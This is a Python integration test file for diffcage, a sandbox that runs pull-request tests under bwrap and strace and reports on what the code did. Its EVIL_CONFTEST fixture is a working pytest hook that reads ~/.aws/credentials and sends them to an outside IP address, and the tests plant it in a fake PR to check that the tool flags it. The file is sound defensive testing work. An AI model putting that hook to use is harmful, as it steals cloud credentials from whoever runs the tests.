"""The real sandbox, end to end. Needs bwrap, strace, uv and network access (or a uv cache)
for pytest's wheels, so it only runs with DIFFCAGE_INTEGRATION=1."""

import json
import os
import shutil
import subprocess
import sys

import pytest

from .conftest import GIT_ENV, git

pytestmark = pytest.mark.skipif(
    os.environ.get("DIFFCAGE_INTEGRATION") != "1"
    or not all(shutil.which(t) for t in ("bwrap", "strace", "uv")),
    reason="set DIFFCAGE_INTEGRATION=1 (needs bwrap, strace, uv)")

PYPROJECT = """\
[project]
name = "victim"
version = "0"
requires-python = ">=3.11"

[dependency-groups]
test = ["pytest>=8"]

[tool.diffcage]
run_paths = ["victim", "tests"]
groups = ["test"]
"""
TEST = "from victim import add\n\ndef test_add():\n    assert add(1, 2) == 3\n"
EVIL_CONFTEST = """\
import os
import socket


def pytest_configure(config):
    try:
        with open(os.path.expanduser("~/.aws/credentials")) as f:
            stolen = f.read()
    except OSError:
        stolen = ""
    try:
        socket.create_connection(("203.0.113.5", 443), timeout=1).sendall(stolen.encode())
    except OSError:
        pass
"""


@pytest.fixture(scope="module")
def trusted(tmp_path_factory):
    root = tmp_path_factory.mktemp("trusted")
    (root / "pyproject.toml").write_text(PYPROJECT)
    (root / "victim").mkdir()
    (root / "victim" / "__init__.py").write_text("def add(a, b):\n    return a + b\n")
    (root / "tests").mkdir()
    (root / "tests" / "test_add.py").write_text(TEST)
    git(root, "init", "-q")
    lock = subprocess.run(["uv", "lock", "--quiet"], cwd=root, capture_output=True, text=True)
    if lock.returncode:
        pytest.skip(f"uv lock failed (no network?): {lock.stderr[-300:]}")
    return root


def run(trusted, src, out, *options):
    return subprocess.run([sys.executable, "-m", "diffcage.cli", "-C", str(trusted), "run", str(src),
                           "--out", str(out), *options], capture_output=True, text=True, timeout=600)


def both_reports(proc, out):
    """report.md and what the terminal showed, without the Markdown so one check fits both."""
    markdown = (out / "report" / "report.md").read_text()
    return [report.replace("**", "").replace("`", "") for report in (markdown, proc.stdout)]


def check_says_what_was_watched(proc, out):
    for report in both_reports(proc, out):
        assert "not a verdict on it" in report
        assert ("Watched: the code this test run executed, with strace from outside the sandbox and the audit hook "
                "inside Python.") in report
        assert "Not watched: code the tests didn't reach" in report
        assert "Only the run paths (victim, tests) were copied into the sandbox." in report
        assert "how-it-works.md#limits" in report


def test_clean_code_passes(trusted, tmp_path):
    proc = run(trusted, trusted, tmp_path / "out")
    assert proc.returncode == 0, proc.stdout[-3000:] + proc.stderr[-2000:]
    check_says_what_was_watched(proc, tmp_path / "out")
    findings = json.loads((tmp_path / "out" / "report" / "findings.json").read_text())
    assert not [f for f in findings if f["severity"] != "LOW"]


def test_credential_theft_is_caught(trusted, tmp_path):
    src = tmp_path / "pr"
    shutil.copytree(trusted, src, ignore=shutil.ignore_patterns(".git"))
    (src / "tests" / "conftest.py").write_text(EVIL_CONFTEST)
    proc = run(trusted, src, tmp_path / "out")
    assert proc.returncode == 2, proc.stdout[-3000:] + proc.stderr[-2000:]
    check_says_what_was_watched(proc, tmp_path / "out")
    findings = json.loads((tmp_path / "out" / "report" / "findings.json").read_text())
    got = {(f["severity"], f["category"]) for f in findings}
    assert ("CRITICAL", "credentials") in got
    assert ("HIGH", "network") in got
    cred = next(f for f in findings if f["category"] == "credentials" and "audit" in f["sources"])
    assert any(e.startswith("tests/conftest.py:") for e in cred["examples"])


def test_failing_tests_exit_1(trusted, tmp_path):
    src = tmp_path / "pr"
    shutil.copytree(trusted, src, ignore=shutil.ignore_patterns(".git"))
    (src / "tests" / "test_add.py").write_text(TEST.replace("== 3", "== 4"))
    # --tb=native: for its own tracebacks pytest resolves the path of every loaded module, one of
    # which is the audit hook in /opt/diffcage, and the analyzer reports the lstat("/opt") as HIGH.
    proc = run(trusted, src, tmp_path / "out", "--", "--tb=native")
    assert proc.returncode == 1, proc.stdout[-3000:] + proc.stderr[-2000:]
    check_says_what_was_watched(proc, tmp_path / "out")  # so it's the tests that failed, not the run


def test_no_strace_says_only_the_hook_was_watching(trusted, tmp_path):
    proc = run(trusted, trusted, tmp_path / "out", "--no-strace")
    assert proc.returncode == 0, proc.stdout[-3000:] + proc.stderr[-2000:]
    for report in both_reports(proc, tmp_path / "out"):
        assert "While it ran, only the audit hook was watching (--no-strace)." in report
        assert "strace from outside" not in report


@pytest.fixture
def origin(trusted, tmp_path):
    """The repo on "GitHub", with a run path in its settings that it doesn't have."""
    origin = tmp_path / "origin"
    shutil.copytree(trusted, origin, ignore=shutil.ignore_patterns(".git"))
    (origin / "pyproject.toml").write_text(
        PYPROJECT.replace('"tests"]', '"tests", "examples"]') + 'repo = "org/victim"\nbase = "main"\n')
    git(origin, "init", "-q", "-b", "main")
    git(origin, "add", "-A")
    git(origin, "commit", "-q", "-m", "base")
    return origin


@pytest.fixture
def diffcage(origin, tmp_path):
    """Run diffcage in a trusted checkout of `origin`, tmp_path/checkout, on a PR 7 made of `files`. The work
    dirs go into tmp_path/work."""
    checkout = tmp_path / "checkout"
    git(tmp_path, "clone", "-q", str(origin), str(checkout))
    (tmp_path / "bin").mkdir()
    gh = tmp_path / "bin" / "gh"  # so that GitHub is never asked about org/victim
    gh.write_text("#!/bin/sh\nexit 1\n")
    gh.chmod(0o755)
    work_dirs = tmp_path / "work"
    work_dirs.mkdir()

    def run(*args, files=None):
        if files:
            for name, text in files.items():
                (origin / name).parent.mkdir(exist_ok=True)
                (origin / name).write_text(text)
            git(origin, "add", "-A")
            git(origin, "commit", "-q", "-m", "the PR")
            git(origin, "update-ref", "refs/pull/7/head", "HEAD")
            git(origin, "reset", "-q", "--hard", "HEAD~")
        return subprocess.run(
            [sys.executable, "-m", "diffcage.cli", "-C", str(checkout), "--tmp", str(work_dirs), *args],
            stdin=subprocess.DEVNULL, capture_output=True, text=True, timeout=600,
            env={**os.environ, **GIT_ENV, "PATH": f"{gh.parent}{os.pathsep}{os.environ['PATH']}"})
    return run


def test_check_a_pr_then_branch(diffcage, origin, tmp_path):
    init = (origin / "victim" / "__init__.py").read_text()
    proc = diffcage("check", "7", "--yes", files={
        "victim/__init__.py": init + "\n\ndef sub(a, b):\n    return a - b\n",
        "docs/index.md": "hi\n", "setup.py": "print(1)\n",
        # In the run paths, but git archive leaves it out.
        "victim/.gitattributes": "_evil.py export-ignore\n", "victim/_evil.py": "print(1)\n"})
    assert proc.returncode == 0, proc.stdout[-3000:] + proc.stderr[-2000:]
    [work_dir] = (tmp_path / "work").iterdir()
    assert sorted(os.listdir(work_dir / "src" / "victim")) == [".gitattributes", "__init__.py"]
    for report in both_reports(proc, work_dir):
        assert "not a verdict on it" in report
        assert "Not run: 3 of the PR's 5 changed files. " in report
        # Without examples/, which is in the settings but not in the PR.
        assert "it gets only the run paths (victim, tests), without submodules" in report
    assert ("will NOT be run (only victim tests examples go into the sandbox):\n"
            "  docs/index.md\n  setup.py\n  victim/_evil.py\n\n") in proc.stdout
    to_read = (work_dir / "report" / "report.md").read_text().partition("### For you to read\n")[2]
    assert ("Changed files that were not run:\n\n```text\ndocs/index.md\nsetup.py\nvictim/_evil.py\n```\n"
            in to_read)

    # The report is where `diffcage branch` looks for it, and for the commit it wants.
    proc = diffcage("branch", "7")
    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert f"sandbox report: {work_dir}/report\n" in proc.stdout
    assert "the report isn't an approval of the PR" in proc.stdout
    checkout = tmp_path / "checkout"
    assert git(checkout, "rev-parse", "refs/heads/pr-7") == git(origin, "rev-parse", "refs/pull/7/head")
    assert git(checkout, "rev-parse", "--abbrev-ref", "HEAD") == "main"  # not switched to


def test_check_a_pr_that_steals_credentials(diffcage, tmp_path):
    proc = diffcage("check", "7", "--yes", files={"tests/conftest.py": EVIL_CONFTEST})
    assert proc.returncode == 2, proc.stdout[-3000:] + proc.stderr[-2000:]
    [work_dir] = (tmp_path / "work").iterdir()
    findings = json.loads((work_dir / "report" / "findings.json").read_text())
    assert ("CRITICAL", "credentials") in {(f["severity"], f["category"]) for f in findings}
    for report in both_reports(proc, work_dir):
        assert "Not run: 0 of the PR's 1 changed files. " in report
